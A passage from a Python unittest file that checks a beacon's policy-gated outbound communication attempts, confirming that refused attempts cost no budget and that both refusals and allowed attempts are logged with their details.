        asked = self.record_attempts(beacon)
        self.assertTrue(beacon._egress_act())
        self.assertEqual(asked, ["radio"])

    def test_a_refused_rung_costs_no_budget(self):
        # An attempt spent on a refusal the arithmetic guarantees is an
        # attempt the quieter rungs do not get.
        beacon = self.beacon(hours_dark=4,
                             policy=self.policy([self.rule("radio")]))
        self.record_attempts(beacon)
        for _ in range(5):
            beacon._egress_act()
        self.assertEqual(beacon._egress_spent, 0)

    def test_a_refusal_is_logged_with_its_numbers(self):
        beacon = self.beacon(hours_dark=4,
                             policy=self.policy([self.rule("radio")]))
        self.record_attempts(beacon)
        beacon._egress_act()
        message = "\n".join(self.logged.warnings)
        for needle in ("radio", "rung 3", "way_out_radio"):
            self.assertIn(needle, message)

    def test_an_allowed_attempt_is_logged_with_its_numbers_too(self):
        beacon = self.beacon(hours_dark=5,
                             policy=self.policy([self.rule("radio")]))
        self.record_attempts(beacon)
        beacon._egress_act()
        message = "\n".join(self.logged.warnings)
        for needle in ("rung 3", "way_out_radio", "policy"):
            self.assertIn(needle, message)


if __name__ == "__main__":
    unittest.main()
